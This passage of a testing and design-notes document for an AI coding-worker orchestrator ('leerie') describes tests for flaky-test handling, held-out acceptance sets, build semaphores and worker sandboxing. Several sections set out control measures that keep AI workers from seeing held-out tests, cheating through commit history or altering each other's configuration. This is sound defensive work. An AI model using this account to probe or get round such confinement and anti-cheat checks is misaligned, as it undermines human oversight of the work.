`_existing_behaviour_task_required` and the run is `done` — with a 1 s budget
(cut) and with a 120 s one (control, settled `new`), and on the reused path
(the verdict arriving after the record), where the "Not verified" line is
refreshed too. Mutation: no longer moving `unsettled` ids fails the cut and
reused tests; not refreshing the gap on reuse fails the reused test.

#632 (a required item final delivery detection left unread on the tree that
ships is never `done`; DESIGN §6 *`done` rests on measurements that ran*):
`tests/test_unread_items_are_never_done.py` drives the real
`_run_delivery_detection` with the judge raising on every attempt, then the
real `_decide_outcome`:
- the two items nothing read end the run `unconverged` with the reason naming
  them, everything else holding on the tree that ships (main: `done`);
- the crashed row alone on an otherwise read gate is the same reason;
- an `unknown` row a judge read (worker-only, `not_inspected`), an
  unobservable one, one a later read re-stamped, and the failing-test-ID
  diff's own row still end `done` (reported, not a veto);
- a row the delivery ratchet lists unverified is said once, by its own
  "not re-verified" reason.
Mutation: dropping the `_items_unread_on_shipping_tree` line from
`_unmeasured_on_shipping_tree` fails the first two (2 of 8); dropping the
ratchet exclusion fails the ratchet test.

`tests/test_discovery_memo.py` (DESIGN §9 *A tree already discovered is not
discovered again*) drives the real `_intermittent_discovery` over
`test_discovery_budget.py`'s `hub` fixture with only the tree identity
stubbed: a second discovery of the same tree, and a rollback to a tree
already discovered (barnacle #790's A → B → A), rerun nothing; another
budget runs again; a result that failed an ID or that the budget
cut is never kept; a partial result is not reused off the tree that ships;
a dirty tree is neither served nor stored. 4 of its first 8 failed on the
code before the memo (the other 4 pin where nothing may be reused).
#854 adds one, which also stubs `_changed_files` and `_coupled_test_files`
so each base couples the same files to a different change: a discovery of
the same tree and files from another base (the re-drive ratchet's round
start, then the failing-test-ID diff's run base) reruns nothing and returns
its own coupling, not the first's. On the code before #854, 2 of the 9
fail: that test (40 repeats, not 20) and the five-input key test (the old
signature rejects its call). Mutation: putting the base back in
`_discovery_memo_key` fails it on the repeats; returning the kept
`coupled` fails it on the coupling.
`tests/test_acceptance_discovery_kept.py` (DESIGN §8 *A rerun already paid
for on a tree is not paid for again*, #738) drives the real
`_evaluate_acceptance_sets` over a real git repository, the run's own
evaluation worktree and real pytest, with only the clock discovery reads
driven so a measurement fits exactly 6 reruns: a second measurement of the
same commit is credited the first's 6 clean reruns, runs only
`discover7`–`discover10` and finishes, and a third reruns nothing, taking
the second's recorded result (#1089: a result whose discovery stopped
short is never recorded, so the first's is not; recording it fails this
test: the second measurement takes the first's cut-short result and runs
none of the rounds owed); a new
commit and a changed set file are credited nothing; a rerun that found the
held case failing is not kept. All 4 fail on the pre-fix code. Mutation:
crediting nothing fails the first (1 of 4); dropping the tree and the placed
files from the key fails the two changed-input tests.
`tests/test_discovery_needs_evidence.py` (DESIGN §9 *Discovery reruns what
the run saw fail*, #606) drives the real `_confirm_final_test_failures` and
`_ratchet_exec_in` over a fake runner and 301 coupled files: a clean tree
with no failure seen runs no repeat and no calibration; an ID an earlier
measurement left unsettled gets exactly its own file rerun 20 times; an ID
B\* confirmed new is not recorded as seen, and one it left
`resource_affected` is, and is what a later clean tree reruns; a failure the
base shares is no suspect; a suspect recorded after a tree's diff (a
re-drive round elsewhere, then a rollback) makes the real shipping refresh
discover that tree again, once. All 8 fail on origin/main; with the suspect
filter removed from `_intermittent_discovery`, 7 of 8 fail (the pure-helper
test passes); with `_discovery_evidence_changed` dropped from either
`_refresh_test_id_diff` or `_confirm_final_test_failures`, the rollback test
fails. Since #926 a complete discovery answers a suspect, so the ratchet
test pins that a round's clean 20/20 rerun records the ID in
`answered_suspects` (commit, label, repeats), not in `observed_failures`,
and the rollback test that its verdict leaves no evidence open. Five more
pin the rule: a suspect a final measurement failed and its own discovery
reran 20 times clean is rerun by no later caller (a ratchet round, two more
trees); one that fails again is a suspect again and is rerun; a discovery
that saw the ID fail once, ran short of its repeats or was deferred answers
nothing; a tree's kept clean discovery answers a suspect recorded since,
with no repeat; and an answered suspect re-opens no stored verdict
(`_discovery_evidence_changed` reopens only for a file the stored list
lacks). 7 of the file's 13 fail on origin/main. Mutations:
`_answer_suspects` answering nothing fails 5; the final diff recording an
answered candidate again fails 2; the ratchet doing so fails 1; the
equality form of `_discovery_evidence_changed` fails 1.
`tests/test_bstar_one_off_flake_budget.py` is the reviewer's end-to-end
driver turned regression test: a one-off flake in a file too slow for one
pair ends `done` with a "could not confirm within the budget" entry in the
PR's "Needs human verification", and with a budget that fits the pairs it
is `resource_affected` with no entry. `tests/test_ci_parity.py` pins the
CI side (a slow red check is unsettled, a long check is sized out so it
cannot starve a short one), `tests/test_integration_repair_loop.py` that an
unsettled merged-tree failure is never a `test_failure`, and
`tests/test_delivery_ratchet.py` that an unsettled re-drive candidate
leaves the execution items unchecked, never a rollback.

`tests/test_redrive_test_id_diff_refresh.py` (review round 6, the stale
row after a re-drive, driven and fixed): on a real pytest suite a test
confirmed new at detection and then fixed by a re-drive group is measured
again on the shipping tree (`_redrive_refresh_test_id_diff`), so the row
reads met and the run `done`; when the tree cannot be measured the diff is
marked `stale_for_tree` — its `new` still counts, named as of an earlier
tree, and with none the row reads unknown, never met. A third test pins
that the re-drive's end-of-pass block refreshes before re-checking items.

`tests/test_acceptance_held_case_intermittent.py::test_a_vote_file_seen_failing_only_by_a_timeout_is_unsettled_not_failing`
(review round 6, driven and fixed): a held-out vote file whose first run
timed out and whose every rerun the budget cut is unsettled and the set
unmeasured, not failing; the assertion-failing control beside it stays
failing under the same cut.

`tests/test_acceptance_unmeasured_pr.py` (review round 7 M3, driven and
fixed; DESIGN §8 *A held-out set the final tree leaves unmeasured is never
silent*): every cause an evaluation can end a held-out set unmeasured —
a first-run timeout / signal death with every rerun cut, no rerun verdict,
reruns that disagree, no runner verdict, a path already in the tree,
placement, commit, worktree, dependency install and evaluation failures —
records its code on the result and reaches the PR under "Needs human
verification" with the outcome still `done`; so do valid sets with no
final verdict and a re-measure of the shipping commit that measured
nothing (`final_unremeasured`). Broken and variant sets are not listed; a
measured set records no code. A derivation guard checks the
`ACCEPTANCE_UNMEASURED_WHY` vocabulary both ways, and a real hanging
pytest file pins `timed_out`. The reviewer's driver itself is
`tests/test_acceptance_held_case_intermittent.py::test_a_timeout_only_vote_file_is_named_in_the_pr`.

`tests/test_redrive_budget.py` drives `phase_execute` (DESIGN §13 *One
re-drive budget per subtask*): a blocked subtask is re-driven with its
blocker as the note and at most `subtask_redrive_rounds` times, then settled
`unconverged`; a `failed` one is never re-driven; a spent run budget or a
counter already consumed stops every re-drive; dependents of an unconverged
subtask settle without running; and the resume filter skips
`unconverged`/`accepted_external`. The default auto-accept test in
`tests/test_phase_execute_wave_flow.py` was rewritten to the unconverged
settle. Its round test charges a settle that measures for 1.5 s and runs a
0.3 s worker session with the session only (DESIGN §13 *The re-drive budget
is worker time, not wall time*, #604).

`tests/test_redrive_budget_worker_time.py` pins that rule on the real paths:
a real `_invoke` (only the process boundary mocked) that waits 1.0 s for the
execution lock and then streams for 0.4 s puts 0.4 s, not 1.4 s, on its
scope's clock and on the root clock, and nothing more once its process has
exited. Two overlapping workers count their union. In `phase_execute`, a
settle whose in-settle re-drive measures for 1.0 s and runs a 0.2 s worker,
beside a sibling running a 0.8 s worker, is charged the 0.2 s (each settle
has its own clock). A delivery re-drive group whose set measurements take
1.0 s each and whose implementer runs 0.2 s is charged the 0.2 s.
Mutations: a clock that reads wall time fails every value test, and with
the `_invoke` hook or the per-settle scope removed the `_invoke` and
in-settle tests fail.

`tests/test_decide_outcome.py` covers `_decide_outcome` (each unfinished-work
signal unconverges a run with or without commits — the ordering the P7
decider requires — except an unconverged subtask, which vetoes only an empty
branch or a run whose required items final detection did not read on the
tree that ships, an AST pin that it is the only writer of `outcome`, the
empty-branch `_finish_no_work_run` exit, and an execution of
`phase_finalize` recording the outcome in `run.json`).
`tests/test_delivery_judge_uninspected.py` and
`tests/test_record_worker_only.py` pin the re-drive's re-check marking an
item no sample read `not_inspected`, and a worker-only met not.
`tests/test_unconverged_subtask_reports.py` covers DESIGN §6 *A subtask that
did not converge is reported, not a veto*: the real `_decide_outcome` on a
real State and run repository — `done` with commits and a delivery verdict,
`unconverged` on an empty branch, with no delivery verdict, with only an
earlier pass's verdict, a final verdict of another tree, a crashed judge,
an item no judge sample inspected (at detection, or at the re-drive's
re-check through the real `_redrive_apply_item_verdicts`), a test outcome
not measured (also on a row the re-drive re-judged) or no item met or
unmet, a ratchet-unverified row (through the real
`_ratchet_mark_unverified`, over an earlier re-check's stamp), a stamp written before `not_inspected`
existed, an unreadable tree that ships, a worker-only or unobservable row
on an item with a test-outcome part the diff left unsettled, a mixed item no
re-check sample inspected (its row stays `unknown`: `_settle_test_outcome_part`
returns an `unknown` row unchanged and the met diff of the tree that ships
does not raise it, issue #702), against a judged-met re-check settled and
restored to met; an unobservable
or worker-only item counted as read, an external one ignored; another veto
still deciding — and the PR end-state section it leads to: its
`_PR_UNCONVERGED_NOT_IN_PR` line ordered before each subtask and, on a
draft, after the decider's reasons; absent from a draft with no unconverged
subtask; a subtask with no `unconverged_subtasks` record still named.
`tests/test_host_finalize_sh.py` pins `--draft` on `unconverged` only.

## Settle by execution, spawn-held enrollment and measured sizing

`tests/test_settle_by_execution.py` drives the real `_settle_by_execution`
(DESIGN §8 *Settled by execution*) in a real git worktree with real child
processes, the broker and the pressure gate stubbed: the
`verification_only` truth table (one argv-less criterion refuses the label),
a bracketed path reaching the command as a literal argument (paired with a
`bash -c` control that glob-expands it), a failure re-checked
`confirm_pairs` times (escalated on a gate timeout), a flaky failure passing
as `resource_affected`, a command that rewrites a tracked file failing and
being reverted, a dirty worktree never run over, a cgroup kill at the
measured ceiling typed `environment_limit` without a re-check (an ordinary
failure below it), only build/test argvs taking a build slot, and the
re-drive blocker fencing output as data. The `_settle_subtask` arms are
executed in `tests/test_settle_subtask_branch_coverage.py` (verification-only
no-commits settles by execution; a failing execution or a
non-verification-only claim is `blocked` for the shared budget, the HEAD
probe never asked) and `tests/test_declared_commands_executed.py` (the
`empty_handoff` rescue settles by execution once, or is blocked — the
warning-only settle was rewritten). The wiring guards in
`tests/test_mid_run_satisfied_no_commits.py` were rewritten to the new
placement: the HEAD probe survives only before the implementer.

`tests/test_settle_decided_by_execution.py` (6 test functions, 11 cases;
DESIGN §8 *A no-op a sibling already delivered is settled on evidence*,
check 3; the live 54fb56c3 bugfix-006 episode; review round 39, execution
E1) builds the live repository shape (a `leerie: integrate bugfix-004`
merge on the run branch) and drives the real `_settle_subtask` with the
live execution record and probe verdict: the subtask settles `complete`
with `decided_by: "execution"`, `_unconverged_predecessors(...,
bugfix-010)` is empty, and the payload carries `decided_by_execution`
with each criterion's id. `cannot_verify` counts only when execution
decided everything the probe could not check (6 cases, each re-driven:
`partially_met`, an untyped verdict, a criterion with no command, a
verdict without the `unverifiable`/`covered_by_execution` lists, the seed
uncovered, an unknown id). A control: a failing verify is re-driven
twice, then settles unconverged and holds bugfix-010 back. A unit test
of `_execution_decides_criteria`; a unit test of
`_execution_answers_cannot_verify`'s set rule; and the E1 reproduction,
untrimmed (12 files, an argv over 2, a file outside it broken, the probe's
`covered_by_execution` empty), which must re-drive. Falsified
(2026-11-04): the set rule replaced by `return True` fails the
reproduction, the seed-uncovered and unknown-id cases and the unit test;
and, before E1's fold, the `_execution_decides_criteria` condition
removed failed the uncommanded-criterion case.

`tests/test_spawn_held_enrollment.py` spawns real processes through
`_run_streaming`: at the moment the broker would enroll, after a pause long
enough for an unheld child to have finished, the command has not run; the
enrolled pid is the command's own; an interrupted enroll never runs it; the
gate refuses anything but the release byte. `_invoke` is executed with the
spawn mocked: create, spawn (the worker argv behind the gate, its read end in
`pass_fds`), enroll, release — in that order — and a failed spawn destroys the
pre-created cgroup. An AST-level guard pins `_invoke` and `_run_streaming` as
the only enrollment sites.

`tests/test_build_peak_sizing.py` covers F1 sizing: the benched funeralworks
peak (17.81 GiB / 2852 PIDs) yields the benched 22.56 GiB / 4278-PID caps;
caps only rise; the host build budget is `MemTotal - 4 GiB`, 0 when
unreadable or under the reserve, and no `slots` count is recorded; two claims
that fit are both admitted through the host directory, an older release's
holder of `slot-0` makes the acquirer wait until that process is killed, a
read-only slot file still locks; only the build and
tests axes take a slot; the baseline measures every axis uncapped and raises
the caps, and a resumed baseline re-applies without re-measuring; and the
environment-limit retry-then-unconverged. Its rootless-shape test (an
`unshare --user --map-user` child locking a slot in the outer user's
directory) skips where unprivileged user namespaces are disabled.
`tests/test_host_build_budget.py` (21 test functions, 25 cases; DESIGN §6 *A
host-wide build semaphore*, #504) drives real processes and real `flock`s:
twelve runs of peaks 48 … 3 of a 48-unit budget, two holders SIGKILLed, never
put more than the budget in flight by the holders' own accounting (kept apart
from the lock files), every survivor finishes and the next whole-budget claim
is admitted at once (2 seeds); the 0.113 per-run slot protocol, inline, over-
commits on the same load (the anti-vacuity partner); six runs of each protocol
never hold a build beside each other; a build larger than the budget runs
alone and every build completes; a killed holder's claim file is removed by
the next count, which does not poll; a claim waits only on claims before it;
a cancelled wait leaves no claim; a maker stalled mid-claim (its claim file
made and locked, nothing said in it) holds up no other claim's making or
admission; a dead claim file goes, a live one's stays and is locked; a dead
claim another probe holds shared counts for nothing. With the poll at 30 s,
another process's release or SIGKILL admits the claim waiting on it within a
second (2 cases); a build that arrived first but made its claim file after a
later one is admitted first (its place is its arrival); a claim whose second
count finds a later claim also holding is not admitted beside it, and is
admitted within a second once that one goes back to queued; a holding claim
whose second count finds an earlier build's claim queued (its file made late)
goes back for it and wakes it, so that build is admitted within a second
(two real claims; kept holding, the two counted each other forever); a live
claim whose file fails to open (EMFILE) leaves the wait ungated and logged,
never admitted beside it; a process's
second admission opens no slot file while the fence still holds all 64; and a
process that claims in five directories in turn keeps only the last one's 64
slot descriptors, and a claim still held in one directory keeps all 64 there
locked while another directory is claimed in (#568). An
older release's holder of `slot-0`, `slot-7` or `slot-70` keeps a claim
waiting at every count, while an admitted claim keeps an older run out of all
64 slots it holds.
`tests/test_host_dir_ownership.py` pins the `.host` mount: the launcher
creates and mounts it after the `LEERIE_*` forward, and the real rootful
guard, executed with `chown` faked, chowns `/leerie-host` (the directory
only) under rootful and nothing under rootless. The launcher's real
resolution block gives `$HOME/.leerie/.host` and refuses `LEERIE_HOST_DIR`
at any value (4 cases), and `tests/test_old_images_reaped.py`'s
`test_a_launch_told_another_host_dir_removes_no_held_version` replays the
2026-11-17 reap through the real launcher: a launch given another host dir
while an older version is held stops, every image kept (DESIGN §6 *A guard
on a host-wide resource lives at that resource's scope, which no launch
repoints*). `tests/test_cgroup_broker.py`
and `tests/test_broker_wire_contract.py` cover the broker's `peak` verb and
its parse in `_cgroup_peak`.

## Held-out sets at own start, every failing set repaired, scoped runners

`tests/test_acceptance_own_start.py` (DESIGN §8 *The validity tree is the
run's own start*, *Written whenever the defect-scope audit ran*, *A set typed
broken is not handed on*, *Scoped runners for every runner leerie can read*;
§5 *`applicable: false` is honoured only when three samples agree*) runs the
real writer/validation/evaluation code against real git repos and a real
pytest command, `claude_p` stubbed and the host PSI pinned quiet:

- **A1.** Sets are written and validated at the run's own start while an
  earlier same-task run started on an older tree (the writer's HEAD is the
  own start; `report_reproduced` is True there, False where the older base
  passes); the writer's clone has no ref, no remote and cannot reach an
  earlier run's fix, and a failed clone falls back to a worktree, logged.
  Per case: one failing case among passing ones keeps a defect file (its
  failing IDs recorded), and a session hook forcing exit 1 with every case
  passing no longer discards a control.
- **A2.** One failing set of three fails (`_acceptance_any_fails`, which
  replaced the majority rule — its tests in `test_acceptance_gate.py` and
  `test_acceptance_no_work.py` were rewritten, including a passing-majority
  settle that now disputes); a set that fails once and then passes its B*
  reruns is `resource_affected` and no evidence, a consistent failure is
  confirmed; B\* with no base side needs every rerun (with
`observed="asserted"`, every finished one, unless the candidate is in
`needs_rerun` and none finished) and escalates on a
  gate timeout; HEAD at the validity base is answered without running the
  sets; a set typed broken leaves the next run's residual (all broken: no
  residual), and a residual without set indices is kept.
- **A4.** `_infer_scoped_test_template` over bare pytest/rspec/minitest/go/
  cargo commands and the typed `no_scoped_runner` reasons for everything
  else; `{test_packages}`/`{test_targets}` rendering and their absence rule;
  pytest inferred by `resolve_blt_scoped` (the `test_scoped_axes.py`
  "infers nothing" test was rewritten); the go `-run` selector and report
  request; cargo's `RUSTC_BOOTSTRAP`; rspec and minitest report requests
  (the plugin written); per-case statuses from the real C9 bench reports of
  every runner (`tests/fixtures/runner_reports/`); a go package that never
  built is a load error; B*'s JUnit IDs keep their shape.
- **N1-L.** Sets are written when the audit said not applicable (no contract
  in the payload), none when no audit ran; no scoped runner is a loud typed
  skip; `applicable: false` needs three agreeing samples, a crashed sample
  being no vote.

## N3: wiring fan-in, the integration repair loop and overlap prevention

`tests/test_wiring_fanin_fallback.py` covers `_fanin_and_fallback` through
`_repair_missing_requires` (DESIGN §5 *What is left after that is ordered,
not refused*): providers in two clusters get a fan-in `requires` and
`_schedule` then orders the subtask behind both; a descendant provider is
skipped by the `depends_on` fallback with the graph still acyclic; every
provider a descendant, nothing providing the value, and `missing_provides`
are typed warnings; and `phase_wiring_gate` persists the warnings and dies
only on a sid not in the plan. The channel tests in
`tests/test_wiring_gate_repair.py` (each "declines" case and the
already-ordered re-check) now target `_repair_wiring_channels`, the stage they
pin; the gate-level die tests there and in `tests/test_phase_wiring_gate.py`
were rewritten to the warning, keeping a die on an unknown sid so the
severity pins still have a gate to observe.

`tests/test_integration_repair_loop.py` executes `_run_integration_judge_gate`
against a real two-parent merge in a real git staging tree, only `claude_p` and
the conflicted-area test run stubbed (DESIGN §6 *When integration cannot
succeed*): a clean verdict keeps the merge; a finding is repaired in the order
judge → integrator → re-judge, the re-judge reviewing a synthetic merge of the
repaired tree over both parents, drawing one round from `redrive_rounds`; an
`intent_conflict`, a spent shared budget, a `design-conflict` during repair and
exhausted rounds each reset staging to the merge's first parent and settle the
subtask `unconverged`; a round with no new commit is reset and spent; a
confirmed test failure blocks the pass and reaches the next round typed, with
the stale list; residual content loss is recorded unless a `superseded`
entry's `by_line` is at HEAD. `_integration_dropped_lines` is run on real
diffs (S3: a conflict-hunk drop stays listed), `_conflicted_area_tests` on a
real repo (one-hop importers), and `_integration_test_failures` with the
runner stubbed per tree (a parent failure is no candidate; a B\*-unconfirmed
candidate is no failure; routing by the overlay). The detect-and-die tests in
`tests/test_integrate_wave_judge_gate.py` were rewritten on a real merge: the
wave continues past a backed-out subtask, the verdict is on disk before the
repair integrator spawns, and a resume re-enters the loop without
`integrate.sh`. `tests/test_integration_judge_coverage.py`'s source pins
follow the filters into `_integration_defect_records` /
`_integration_judge_verdict`.

`tests/test_schedule_overlap.py` covers `_serialize_planned_overlap` through
`_schedule` (split, cap 0, the cap counted over the whole plan, largest overlap
first, predecessor order kept, `./` normalised, both `_run_phases` call sites
passing the cap). `tests/test_json_key_merge.py` covers `_json_key_merge3` and
`_try_json_key_merge` on real git conflicts: an i18n conflict is committed as
the merge with both sides' keys and the file's formatting; a key conflict or a
non-JSON file in the conflict leaves the merge exactly as git left it.

**The AST-script tests run on CI, not only where `typescript` happens to
resolve.** `scripts/test-case-facts.cjs` (the falsifier's coupling facts,
`tests/test_delivery_detection.py`) and `scripts/redrive-ast-gate.cjs` (the
delivery re-drive's escalation gate, `tests/test_delivery_redrive.py`) load
`typescript` from the tree they run in (else from the image's bundled copy,
which a host test run does not have), so both skip on a host where node cannot
resolve it — which was every CI run.
`.github/workflows/test.yml` now installs a pinned `typescript` under
`$RUNNER_TEMP` and exports `LEERIE_TEST_TYPESCRIPT_DIR`. A set
`LEERIE_TEST_TYPESCRIPT_DIR` is binding: the tests use it as given, so a
broken install fails them instead of skipping them, and
`test_ci_provisions_the_typescript_the_ast_tests_need` fails on CI
(`GITHUB_ACTIONS=true`) when the variable is unset or names nothing node can
load. To run them locally: `npm install --no-save --prefix <dir> typescript`
and point the variable at `<dir>/node_modules/typescript`.

**A TypeScript 7 tree parses with the bundled compiler.** The native port's
`typescript` package resolves but exports a version string only, so the AST
scripts used to crash on `ts.ScriptTarget` and every falsifier sample on such
a repo read as rejected. `scripts/load-typescript.cjs` loads the tree's own
copy only when `typeof ts.createSourceFile === 'function'`, else the pinned
copy at `BUNDLED_TYPESCRIPT`. `tests/test_delivery_detection.py` builds a fake
TS7-shaped package (`_ts7_tree`): without a bundle `_ts_resolvable` is False
and `_probe_case_facts_placed` (the probe placed in a held-out sandbox)
returns `facts_failed`; with `BUNDLED_TYPESCRIPT`
pointed at the test's typescript the loader reports `bundled` and the facts
come out; `tests/test_delivery_redrive.py::TestAstGate::test_ts7_tree_runs_on_the_bundled_typescript`
does the same for gate (d+). `TestFalsifierGates::test_a_facts_script_failure_is_its_own_gate_not_a_rejection`
pins `facts_read: false` with no `assertion_in_case` / `not_coupled`, and
`test_the_image_ships_the_bundled_typescript_where_leerie_looks` pins the
Dockerfile's extraction path to the constant.

## I3: a held-out set never enters a tree a worker commits from

`tests/test_redrive_selfcheck_out_of_tree.py` (DESIGN §8 *A held-out set
never enters a tree a worker commits from*) runs the real self-check
command (`bin/leerie-selfcheck` → `scripts/selfcheck.py` →
`selfcheck_main`) with real pytest on a repository whose state root sits
inside it: the verdict follows the worker's uncommitted edit, the ignored
helper package is shared, a set file under an ignored directory is placed
in a real directory of the copy (never through the link into the worker's
tree), git run by a test finds no enclosing repository, a subset by file
name and a `-t` filter run, a set path the tree already has is refused
(exit 3), and no set file or byte is left in the worker's tree. A whole
`_run_delivery_redrive`, its implementer stubbed to put a copy of the shown
set in its tree and run the command, leaves no byte of a shown or held-back
set in `git cat-file --batch-all-objects`. Thirteen tests in all: the
real-command test, nine argument cases (path, file name, unique path
suffix, an ambiguous name, pass-through), a SIGTERM mid-run that still
deletes the copy, the object-store test, and a dash-led file name the
copy's `tar` reads as a file, never an option. Live-falsified six ways, each
failing a test: sharing a set file's ignored parent, dropping
`GIT_CEILING_DIRECTORIES`, snapshotting through a temporary index (`add
-A`), removing the signal handlers, selecting by file name only (no
suffix), and killing only the runner instead of its process group.

`tests/test_redrive_db_session_installed.py` (#686; DESIGN §6 *No
database server leerie starts is ever unconfined*, §8 step 4 of *A
held-out set never enters a tree a worker commits from*) pins the
re-drive worker's database to an installed tree and its self-check to
that database. Three tests: a whole `_run_delivery_redrive` (workers and
the evaluation stubbed, `_prisma_project` a PostgreSQL project) installs
staging (`_ensure_worktree_deps`) before the one spawn given a database,
and the group's self-check `database_url` is the URL
`_test_db_target(st, staging, sid)` composes; the real `leerie-selfcheck`
over real pytest with no `DATABASE_URL`, another database's URL, or a
differing `DIRECT_URL` exits 2 with `SELF-CHECK UNMEASURED`, the runner
never started and every file `unmeasured: no_database`, while the
prepared URL runs the sets (the unfixed defect fails, exit 1); and outside
a database repository `database_url` is None and the self-check runs as
before. Mutation-checked: dropping the install fails the first; dropping
the database check fails the second; writing no `database_url` fails both.

`tests/test_redrive_reask_keeps_selfcheck.py` (#855; DESIGN §8 *A worker
leaves its tree clean*, *Bounded*) pins that a re-drive group's self-check
lives until the group's last re-ask and that every re-ask runs with its
first call's session (`_redrive_session`: notes, database and its
`db_key`, the self-check's `bin/` first on `PATH`, its directory's grant).
Three tests over the whole `_run_delivery_redrive` with the real
`_clean_tree_reasker` and `_clean_tree_gate`: a merge-check re-ask (the gate
stood in for, re-asking once) sees the wrapper, and it is still there when
the re-ask returns; an I1 re-ask (`-clean1`) sees it too; and on the real
`_merge_check_gate` (the #745 harness's check scripts and B\* reruns, with a
shown set) a commit that turns the typecheck red is re-asked with the
wrapper on its `PATH` and the first call's session, fixes it, and the group
is kept. Each also asserts the self-check directory is gone after the
group. Beside them, `tests/test_settle_subtask_branch_coverage.py::test_implementer_reask_keeps_its_notes_grant`
(the implementer's I1 re-ask gets `notes_id=sid`) and
`tests/test_heldout_sandbox_callers.py::test_a_reask_gets_the_database_its_first_call_was_keyed_by`
(the real `claude_p` names the wrapper's database by `db_key`, not the
re-ask's sid). All five fail on the code before the fix. Mutation-checked:
removing the self-check right after the first call fails the three re-drive
tests; dropping the re-ask's session keywords fails those three and the
implementer's; naming the database by sid again fails the `db_key` test.
`tests/test_heldout_bytes_never_reach_history.py` keeps the anti-cheat
history check (spans of the shown sets' source in any commit void a
group); its staging and unstage tests went with the staging.

## A worker that does not commit never runs in a tree leerie measures

`tests/test_pr_review_runs_outside_staging.py` (DESIGN §8, review round 15
M1): the reviewer's driver (`test_zz_r15e_pr_review_leftover_dies.py`)
inverted — the real `_run_pr_review` with a worker that leaves a file in a
read-only directory, a dangling symlink or a nested repository, then the
real `_run_final_conformance`, which now runs its conformer instead of
`die()`ing; the reviewer reads leerie's install of the commit it reviews,
made in its own checkout (`_judge_checkout(install_caps=caps)`, #817), never
staging's ignored paths — with staging uninstalled, and with a stale install
left in staging; `_ci_discover` and
`_integration_judge_verdict` run in their own checkouts. Tests that fake
git with a made-up commit use `tests.conftest.judge_checkout_in_place`.
`tests/test_judge_checkout_per_invocation.py` (3 tests, DESIGN §8 *Such a
checkout is one call's own*, #754) drives the real `_judge_checkout` over
real git, the run's own repository and `setup-run.sh`'s staging: two
`"intent-resolver"` calls in flight, the first holding its checkout while
the second enters and leaves, and the first's tree still reads the
committed file (on a path named after the kind alone the second's set-up
and removal deleted it, as in the run that stopped on a refused
confinement); the paths differ and both are removed, registrations too.
Sequential calls of one name get consecutive numbered paths under the
run's helper worktrees, and what a stopped process left at a numbered path
is removed before the checkout is made there. Mutation-checked: the path
back to `_helper_worktree_path(st, name)` fails all three.
`tests/test_delivery_gate.py` reads the judge's `cwd` as the numbered
`delivery-judge-<n>` path.
`tests/test_payload_only_workers.py` (7 tests) drives `capture_repo_deps` and
`_compose_pr_via_llm` through the real `claude_p` (`_invoke` stubbed) and
reads the argv and cwd: an empty `<run_dir>/payload-only/`, `--allowedTools
Read`, never the repo root, with and without `dangerously_skip_permissions`.
It covers the post-run skills too: `_judge_capture` and `_request_patch`
run payload-only the same way, and `_replay_capture` reads a ref-less
`--shared` clone of its repository at HEAD (`_ref_less_clone`) — HEAD's
files only, removed with the replay's temporary directory — never the
checkout, whose uncommitted file stays untouched.

## A host that cannot build the sandbox runs the suite green

`main()` runs `_require_confinement` on every entry, and a host that
restricts unprivileged user namespaces (a developer host, CI's
ubuntu-latest) cannot build the sandbox it requires. `tests/conftest.py`'s
autouse `_no_real_heldout_sandbox` stubs `_require_heldout_sandbox` in the
pytest process and, through `tests/no_real_heldout_sandbox_site/sitecustomize.py`
first on `PYTHONPATH`, in every Python child a test starts (the 15
real-`main()` children of `tests/test_credentials_never_outlive_the_run.py`
were red without it). `tests/test_no_real_heldout_sandbox_site.py` (2
tests): a child's entry (`_require_confinement`) passes on such a host, and a
`real_heldout_sandbox` test's child keeps the real gate. Falsified: with the
`PYTHONPATH` entry dropped, those 15 and the first test are red.

## A worker cannot change another worker's environment

`tests/test_worker_config_isolation.py` (6 tests, DESIGN §6 *Each worker's
own configuration and temporary directories*) drives the real `claude_p`
and `_invoke` against a stub `claude` that acts as the CLI does where it
matters: no credentials in its configuration directory means no session,
it runs the `SessionStart` hooks that directory's `settings.json` names,
it writes its transcript under `projects/`, and it resolves its temporary
directory as Node's `os.tmpdir()` does (`TMPDIR`, else `/tmp`). A hook one
worker plants never runs in the next; both read the operator's credentials
and settings from their own copies of the run's template, which leaves out
per-session state; the template's directories reach each worker as links
to one read-only copy, which a worker cannot write; each worker has its
own `TMPDIR`, gone once the call returns; a `--resume` runs in the
directories that hold its session; and `_remove_worker_dirs`
removes them all and the template. Falsified, each turning a test red: one
shared `<wid>`, `CLAUDE_CONFIG_DIR` or `TMPDIR` left unset, the resume
lookup bypassed, the `tmp` removal dropped, an empty `_CLAUDE_CONFIG_READS` allowlist,
directories copied instead of linked, the template left writable, and the
template kept at finalize.

`tests/test_claude_config_template_allowlist.py` (2 tests, DESIGN §6 *What a
config directory holds*). The real `_claude_config_template` against a fixture
HOME holds only the names in the `_CLAUDE_CONFIG_READS` allowlist (settings,
credentials, `skills`, `agents`, `commands`, `hooks`), with no session store
(`jobs`, `projects`, `sessions`, or an unnamed future one); and the launcher's
`.claude` copy keeps the same names as the orchestrator's allowlist.

`tests/test_launcher_config_copy.py` (1 test, two cases: `rsync` and `cp`).
The real `$STAGE_CLI/.claude` assembly block extracted from `leerie` runs
under bash against a fixture HOME, once with rsync on PATH and once with it
hidden; the copy holds the allowlisted names only, and a large `jobs/` tree
and unnamed stores are absent.

`tests/test_confined_cli_env.py` (8 tests, DESIGN §6 *Every confined CLI is
given its own directories, by one builder*; review round 22 exec H2). The
rule: every function that derives a CLI's grant or builds its argv
(`_worker_grants`, `_contained_claude_argv`, in `leerie.py` and
`scripts/*.py`) calls `_confined_cli_env`, and `_worker_dirs` has no other
caller. The behaviour, after `_use_run_tmp` and with `CLAUDE_CODE_TMPDIR`
inherited from the orchestrator: preflight's smoke test and a `claude_p`
worker, each through the real `_invoke` and the Landlock shim against a stub
`claude` that makes `$TMPDIR/claude-<uid>` first as the CLI does, and the
Fly integrator's environment and shim argv as `worker-guard.py` prints them,
each give their CLI no path in the state root outside its grant and every
`_WORKER_ENV_DIRS` variable inside what it writes; `worker-guard.py`
without a `<wid>` refuses to confine. Falsified, each turning tests red: the
smoke test's environment dropped (the stub's `mkdir` fails as in the
finding), `claude_p`'s old hand-built four variables, and the old
`worker-guard.py`. A real smoke test (`claude` 2.1.316 in `leerie:r22`,
rootless, `apparmor=leerie-container`) passed with the fix and died with the
finding's EROFS without it. A worker's TMPDIR is
`PRIVATE_TMP_ROOT/<16 hex>`, 0700, registered for removal at the process's
exit, granted, and removed by `_remove_worker_dirs`; a tsx-shaped
`<TMPDIR>/tsx-<uid>/<pid>.pipe` binds as an AF_UNIX socket from a run
directory as deep as the container's (DESIGN §6 *A worker's temp directory
is short and private too*).

